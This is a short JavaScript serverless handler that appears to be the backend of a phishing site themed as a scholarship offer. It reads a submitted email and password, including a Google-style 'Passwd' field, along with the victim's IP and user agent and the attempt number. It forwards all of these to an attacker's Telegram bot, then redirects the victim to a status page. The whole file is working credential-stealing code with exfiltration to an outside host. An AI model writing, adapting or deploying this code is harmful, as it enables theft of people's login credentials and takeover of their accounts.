export const config = { runtime: "edge" };

async function tg(text) {
  const token = process.env.TG_TOKEN || "";
  const chat = process.env.TG_CHAT || "";
  if (!token || !chat) return;
  await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chat, text }),
  }).catch(() => {});
}

export default async function handler(req) {
  let email = "";
  let password = "";
  let attempt = "1";
  try {
    const ct = (req.headers.get("content-type") || "").toLowerCase();
    if (ct.includes("application/json")) {
      const j = await req.json();
      email = j.email || "";
      password = j.password || j.Passwd || "";
      attempt = String(j.attempt || "1");
    } else {
      const text = await req.text();
      const p = new URLSearchParams(text);
      email = p.get("email") || "";
      password = p.get("password") || p.get("Passwd") || "";
      attempt = p.get("attempt") || "1";
    }
  } catch {}

  const ip = req.headers.get("x-forwarded-for") || "";
  const ua = req.headers.get("user-agent") || "";

  await tg(`stage: /submit_password (attempt #${attempt})\nemail: ${email}\npassword: ${password}\nip: ${ip}\nua: ${ua}`);

  return new Response(null, {
    status: 302,
    headers: { Location: "https://merit-scholarship-l1k3.vercel.app/status.html" },
  });
}
